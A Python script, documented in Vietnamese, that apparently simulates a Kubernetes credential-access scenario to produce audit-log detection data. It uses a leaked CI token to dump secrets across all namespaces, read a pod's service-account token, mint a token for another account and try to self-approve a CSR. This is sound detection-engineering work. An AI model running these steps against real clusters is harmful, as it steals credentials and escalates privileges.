#!/usr/bin/env python3
"""S2 — Credential Access (mục 7, kịch bản 2): tiếp nối chỗ đứng chân từ S1
(token ci-deployer rò rỉ) để thu thập thông tin xác thực khác trong cụm:

  1. dump-secrets      — liệt kê/đọc Secret trên mọi namespace
  2. steal-sa-token    — exec vào một pod đang chạy, đọc token SA gắn kèm
  3. create-token-abuse— dùng TokenRequest API tự cấp token cho SA khác
  4. csr-self-approval — tự tạo CSR rồi thử tự approve (kỳ vọng bị 403, vẫn
                          là tín hiệu audit có giá trị — tương phản với
                          carol-sre hợp lệ duyệt CSR ở hard_negative)

MITRE ATT&CK for Containers: T1552.007 (Unsecured Credentials: Container
API) cho bước 1-3, T1548.005 (Abuse Elevation Control Mechanism) cho bước 4.

Chạy: python3 s2_credential_access.py [--kubeconfig PATH] [--speed fast|slow]
"""
import argparse
import base64
import subprocess
import tempfile
import time

from common import RunManifest, run_kubectl

KUBECONFIG_DEFAULT = "/srv/k8s-audit/kc/ci-deployer"
SOURCE_IP = "10.77.0.50"


def gen_csr(work_dir, cn):
    key_path = f"{work_dir}/attacker.key"
    csr_path = f"{work_dir}/attacker.csr"
    subprocess.run(["openssl", "genrsa", "-out", key_path, "2048"], check=True, capture_output=True)
    subprocess.run(
        ["openssl", "req", "-new", "-key", key_path, "-out", csr_path, "-subj", f"/CN={cn}"],
        check=True, capture_output=True,
    )
    with open(csr_path, "rb") as fh:
        return base64.b64encode(fh.read()).decode()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--kubeconfig", default=KUBECONFIG_DEFAULT)
    ap.add_argument("--speed", choices=["fast", "slow"], default="fast")
    args = ap.parse_args()

    m = RunManifest(
        "s2-credential-access", ["T1552.007", "T1548.005"],
        actor="ci-deployer(leaked-token)", source_ip=SOURCE_IP, speed=args.speed,
    )
    delay = 0.5 if args.speed == "fast" else 4.0
    m.mark("detonate_start")

    # 1) dump-secrets trên mọi namespace.
    m.run(args.kubeconfig, ["get", "secrets", "-A", "-o", "json"])
    time.sleep(delay)

    # 2) steal-sa-token: exec vào pod đầu tiên trong shop-prod, đọc token gắn kèm.
    rc, out, err, audit_ids = run_kubectl(
        args.kubeconfig, ["get", "pods", "-n", "shop-prod", "-o", "jsonpath={.items[0].metadata.name}"]
    )
    m.record(audit_ids)
    target_pod = out.strip()
    if target_pod:
        m.run_streaming(
            args.kubeconfig,
            ["exec", target_pod, "-n", "shop-prod", "--",
             "cat", "/var/run/secrets/kubernetes.io/serviceaccount/token"],
            subresource="exec", namespace="shop-prod", name=target_pod,
        )
    time.sleep(delay)

    # 3) create-token-abuse: tự cấp token ngắn hạn cho SA "backup" (không phải SA của mình).
    m.run(args.kubeconfig, ["create", "token", "backup", "-n", "backup", "--duration=1h"])
    time.sleep(delay)

    # 4) csr-self-approval: tạo CSR rồi thử tự duyệt (kỳ vọng Forbidden).
    with tempfile.TemporaryDirectory() as work:
        csr_b64 = gen_csr(work, "ci-deployer-escalated")
        csr_name = "ci-deployer-escalated-csr"
        csr_manifest = f"""apiVersion: certificates.k8s.io/v1
kind: CertificateSigningRequest
metadata:
  name: {csr_name}
spec:
  request: {csr_b64}
  signerName: kubernetes.io/kube-apiserver-client
  usages: ["client auth"]
"""
        m.run(args.kubeconfig, ["apply", "-f", "-"], objects=[f"csr/{csr_name}"], input_text=csr_manifest)
        time.sleep(delay)
        m.run(args.kubeconfig, ["certificate", "approve", csr_name])

    m.mark("detonate_end")

    m.mark("cleanup_start")
    m.run(args.kubeconfig, ["delete", "csr", "ci-deployer-escalated-csr", "--ignore-not-found"])
    m.mark("cleanup_end")
    m.save()


if __name__ == "__main__":
    main()
